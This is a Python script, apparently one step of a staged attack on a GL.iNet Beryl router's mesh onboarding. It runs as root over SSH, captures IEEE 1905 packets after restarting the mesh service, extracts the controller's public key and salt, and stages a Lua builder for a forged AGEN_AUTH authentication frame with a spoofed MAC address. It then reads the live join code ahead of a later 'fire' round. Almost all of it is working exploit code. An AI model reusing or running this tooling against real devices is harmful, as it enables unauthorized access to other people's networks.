"""ROUND (the key round): catch the post-restart 0x0004 burst, extract CTR keypair,
stage the AGEN_AUTH builder.
[1] start in-box tcpdump on eth1 BEFORE restarting gl-mesh; the i1905d startup
    burst (0x0004 VENDOR_SPECIFIC) lands inside the capture (150s window)
[2] pull pcap, find current 0x0004, push L4 to Beryl
[3] module-parser extraction (sliding offsets) -> CTR_PUBKEY + SALT
[4] stage /tmp/_build_auth195.lua (CODE placeholder) so the FIRE round is
    one fast read-code + build + fire + monitor cycle
NO frames fired this round."""
import sys, os, time
sys.path.insert(0, os.getcwd())
import paramiko
from beryl_ssh import BerylSSH

HOST, PW = "192.168.8.1", os.environ.get("GLPW", "__GLPW__")
b = BerylSSH()
def bsh(cmd, t=60):
    try:
        rc, out, err = b.run(cmd, timeout=t)
        return (out or "").strip()
    except Exception as e:
        return "(timeout/err: %s)" % str(e)[:40]

print("== [1] capture BEFORE restart + gl-mesh restart + 150s window ==")
seq = (
    "rm -f /tmp/_f5.pcap; "
    "( timeout 150 tcpdump -i eth1 -s 400 'ether proto 0x893a' -w /tmp/_f5.pcap >/dev/null 2>&1 & echo td=$!; ) "
    "sleep 3; /etc/init.d/gl-mesh restart 2>&1 | head -3; "
    "sleep 120; kill %1 2>/dev/null; "
    "ls -la /tmp/_f5.pcap 2>/dev/null"
)
# simpler: background the tcpdump, restart, sleep, kill by pattern
seq = (
    "rm -f /tmp/_f5.pcap; "
    "timeout 150 tcpdump -i eth1 -s 400 'ether proto 0x893a' -w /tmp/_f5.pcap >/dev/null 2>&1 & "
    "TPID=$!; sleep 3; "
    "/etc/init.d/gl-mesh restart >/dev/null 2>&1; "
    "sleep 140; "
    "kill $TPID 2>/dev/null; "
    "ls -la /tmp/_f5.pcap 2>/dev/null"
)
out1 = bsh(seq, t=200)
print(out1)

print("-- i1905d log: 0x0004 burst after restart --")
print(bsh("grep -a '0x0004' /var/log/i1905d.log | tail -6; grep -ac '0x0004' /var/log/i1905d.log"))
print("-- onboarding flags still armed? --")
print(bsh("uci get gl-mesh.@base[0].onboard; uci get gl-mesh.@base[0].new_join_confirmed; uci get gl-mesh.@base[0].enabled"))

# pull pcap
data = b""
try:
    c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, username="root", password=PW, timeout=20)
    _, so, _ = c.exec_command("cat /tmp/_f5.pcap")
    while True:
        ck = so.read(131072)
        if not ck: break
        data += ck
    c.close()
except Exception as e:
    print("pull fail:", e)
print("pcap bytes:", len(data))

new4 = None; types = {}
if data:
    open(r"e:\backup-j-drive-20261126\novel-writing\beryl_f5.pcap","wb").write(data)
    os.environ.setdefault("ProgramFiles", r"C:\Program Files")
    np_ = r"C:\Program Files\Npcap\W64"
    if np_ not in os.environ.get("PATH",""): os.environ["PATH"] = np_ + ";" + os.environ.get("PATH","")
    from scapy.all import rdpcap
    pkts = rdpcap(r"e:\backup-j-drive-20261126\novel-writing\beryl_f5.pcap")
    CTR = bytes.fromhex("9483c48fcbf7")
    for p in pkts:
        rb = bytes(p)
        if len(rb) > 16 and rb[12:14] == b"\x89\x3a" and rb[6:12] == CTR:
            t = int.from_bytes(rb[14:16], "big")
            types[t] = types.get(t, 0) + 1
            if t == 0x0004: new4 = rb[14:]
    print("Beryl i1905 by type:", {("0x%04x"%k): v for k,v in sorted(types.items())})
    if new4:
        open(r"e:\backup-j-drive-20261126\novel-writing\_f5_l4.hex","w").write(new4.hex())
        print("CURRENT 0x0004 L4 len=%d" % len(new4))
    else:
        print("no 0x0004 in window")

print("\n== [2]+[3] push L4, extract keypair ==")
if new4:
    print(bsh("cat > /tmp/_new4.hex <<'H'\n%s\nH\nwc -c /tmp/_new4.hex" % new4.hex(), t=30))
LUA = r"""
package.path = '/usr/local/lib/lua/5.4/?.lua;' .. package.path
package.cpath = '/usr/local/lib/lua/5.4/?.so;' .. package.cpath
local onbd = require 'gl.mesh.onbd'
local i1905 = require 'gl.mesh.i1905'
local function hexb(s)
  if type(s) ~= 'string' then return 'NA' end
  local t = {}
  for i=1,#s do t[#t+1] = string.format('%02x', s:byte(i)) end
  return table.concat(t)
end
local function hex2b(h)
  return (h:gsub('%x%x', function(c) return string.char(tonumber(c,16)) end))
end
local fh = io.open('/tmp/_new4.hex','r')
if fh == nil then print('no /tmp/_new4.hex'); return end
local hx = (fh:read('*a') or ''):gsub('%s',''); fh:close()
local raw = hex2b(hx)
local ok, c = pcall(i1905.cmdu_from, raw)
if not ok or type(c) ~= 'table' then print('cmdu_from failed: ' .. tostring(c)); return end
local v = c:get_tlv(11)
if type(v) ~= 'string' then print('vendor tlv type=' .. type(v)); return end
print('vendor len=' .. #v)
print('vendor full=' .. hexb(v))
local found = false
-- A) sliding parser
for off = 1, math.min(128, #v - 8) do
  local o, a1, a2 = pcall(onbd.parse_single_pubkey_vie, v:sub(off))
  if o and type(a1) == 'string' and #a1 == 32 and type(a2) == 'string' and #a2 == 32 then
    print('HIT-slide@' .. (off-1) .. ' CTR_PUB=' .. hexb(a1))
    print('CTR_SALT=' .. hexb(a2))
    local f1 = io.open('/tmp/_ctr_pk.hex','w'); f1:write(hexb(a1)); f1:close()
    local f2 = io.open('/tmp/_ctr_salt.hex','w'); f2:write(hexb(a2)); f2:close()
    found = true
    break
  end
end
-- B) structural walk (i1905 VIE: OUI(3)+TYPE(1)+LEN(2BE)+DATA, OUI once at front)
if not found then
  local OUI = v:sub(1,3)
  local p = 4
  while p + 3 <= #v do
    local ty = v:byte(p)
    local ln = v:byte(p+1)*256 + v:byte(p+2)
    local data = v:sub(p+3, p+2+ln)
    print(('VIE@%d type=%d len=%d head=%s'):format(p-4, ty, ln, hexb(data):sub(1,48)))
    if ty == onbd.OUI_TYPE_CNTR_PUBKEY then
      -- attrs rewrap: WLAN EID form dd LEN OUI TYPE sub val...
      local attrs = data
      local wl = string.char(0xdd) .. string.char(3 + 1 + 1 + 1 + 32 + 1 + 32) .. OUI .. string.char(onbd.OUI_TYPE_CNTR_PUBKEY) .. attrs
      local o, a1, a2 = pcall(onbd.parse_single_pubkey_vie, wl)
      if o and type(a1) == 'string' and type(a2) == 'string' then
        print('HIT-walk CTR_PUB=' .. hexb(a1))
        print('CTR_SALT=' .. hexb(a2))
        local f1 = io.open('/tmp/_ctr_pk.hex','w'); f1:write(hexb(a1)); f1:close()
        local f2 = io.open('/tmp/_ctr_salt.hex','w'); f2:write(hexb(a2)); f2:close()
        found = true
      else
        print('walk: rewrap parse failed: ' .. tostring(a1))
      end
    end
    p = p + 3 + ln
    if p > #v then break end
  end
end
if not found then print('NO KEYPAIR EXTRACTED -> firmware pivot confirmed') end
"""
print(bsh("cat > /tmp/_ex5.lua <<'AGNEOF'\n%s\nAGNEOF\n/usr/bin/eco /tmp/_ex5.lua 2>&1; rm -f /tmp/_ex5.lua" % LUA, t=60))
pk = bsh("cat /tmp/_ctr_pk.hex 2>/dev/null").strip()
salt = bsh("cat /tmp/_ctr_salt.hex 2>/dev/null").strip()
print("CTR_PUB :", pk or "(none)")
print("CTR_SALT:", salt or "(none)")

print("\n== [4] stage the AGEN_AUTH builder (CODE placeholder; fire round substitutes) ==")
BUILDLUA = r"""
package.path = '/usr/local/lib/lua/5.4/?.lua;' .. package.path
package.cpath = '/usr/local/lib/lua/5.4/?.so;' .. package.cpath
local onbd = require 'gl.mesh.onbd'
local i1905 = require 'gl.mesh.i1905'
local crypt = require 'gl.mesh.crypt'
local utils = require 'gl.mesh.utils'
local function hexb(s)
  if type(s) ~= 'string' then return 'NA(' .. tostring(s) .. ')' end
  local t = {}
  for i=1,#s do t[#t+1] = string.format('%02x', s:byte(i)) end
  return table.concat(t)
end
local function hex2b(h)
  return (h:gsub('%x%x', function(c) return string.char(tonumber(c,16)) end))
end
local ctr_pk = hex2b(io.open('/tmp/_ctr_pk.hex'):read('*a'):gsub('%s',''))
local ctr_salt = hex2b(io.open('/tmp/_ctr_salt.hex'):read('*a'):gsub('%s',''))
local code = 'CODE'
local agent_mac = 'MAC_24'
local fm = agent_mac:gsub(':%x%x', '')
fm = hex2b(fm)
local o1, apriv, apub = pcall(crypt.gen_x25519_key)
assert(o1, 'keygen failed: ' .. tostring(apriv))
local o2, skey = pcall(crypt.x25519_ecdh, apriv, ctr_pk)
assert(o2, 'ecdh failed: ' .. tostring(skey))
print('shared_key=' .. hexb(skey))
local o3, proof = pcall(onbd.calc_proof, skey, ctr_salt, code)
assert(o3, 'calc_proof failed: ' .. tostring(proof))
print('proof=' .. hexb(proof))
local attrs = string.pack('B', onbd.DATA_TYPE_MAC) .. fm
  .. string.pack('B', onbd.DATA_TYPE_PUBKEY) .. apub
  .. string.pack('B', onbd.DATA_TYPE_PROOF) .. proof
  .. string.pack('B', onbd.DATA_TYPE_FACTORY_MAC) .. fm
local ov, vie = pcall(onbd.build_vie, onbd.OUI_TYPE_AGEN_AUTH, attrs)
assert(ov, 'build_vie failed: ' .. tostring(vie))
print('vie len=' .. #vie .. ' head=' .. hexb(vie):sub(1,40))
local ob, cmd = pcall(i1905.cmdu_new, i1905.CMDU_TYPE_AP_AUTOCONFIGURATION_SEARCH, 0x5A11)
assert(ob, 'cmdu_new failed: ' .. tostring(cmd))
cmd:set_src(agent_mac)
cmd:set_dest('MAC_03')
cmd:set_fid(0)
cmd:set_last_fragment(true)
cmd:set_relay_mcast(true)
pcall(function() cmd:add_tlv_mac(i1905.TLV_TYPE_AL_MAC_ADDRESS_TYPE, fm) end)
pcall(function() cmd:add_tlv_u8(i1905.TLV_TYPE_SEARCHED_ROLE, 0) end)
cmd:add_tlv(i1905.TLV_TYPE_VENDOR_SPECIFIC, vie)
local op, pkt = pcall(function() return cmd:pack() end)
assert(op, 'pack failed: ' .. tostring(pkt))
print('FRAME len=' .. #pkt .. ' head=' .. hexb(pkt):sub(1,24))
local f = io.open('/tmp/_auth195_v5.hex','w'); f:write(hexb(pkt)); f:close()
print('saved /tmp/_auth195_v5.hex')
"""
staged = bsh("cat > /tmp/_build_auth195.lua <<'AGNEOF'\n%s\nAGNEOF\nwc -c /tmp/_build_auth195.lua" % BUILDLUA.replace("CODE", "%%s"), t=40)
# note: placeholder CODE must be substituted at fire time; write it with literal CODE
staged2 = bsh("cat > /tmp/_build_auth195.lua <<'AGNEOF'\n%s\nAGNEOF\nwc -c /tmp/_build_auth195.lua" % BUILDLUA, t=40)
print(staged2)

print("\n== [5] live code (for the fire round) ==")
print(bsh("ubus call gl-mesh status 2>/dev/null | grep -aE '\"code\"|remain' | head -3"))
b.close()
print("\nDONE")


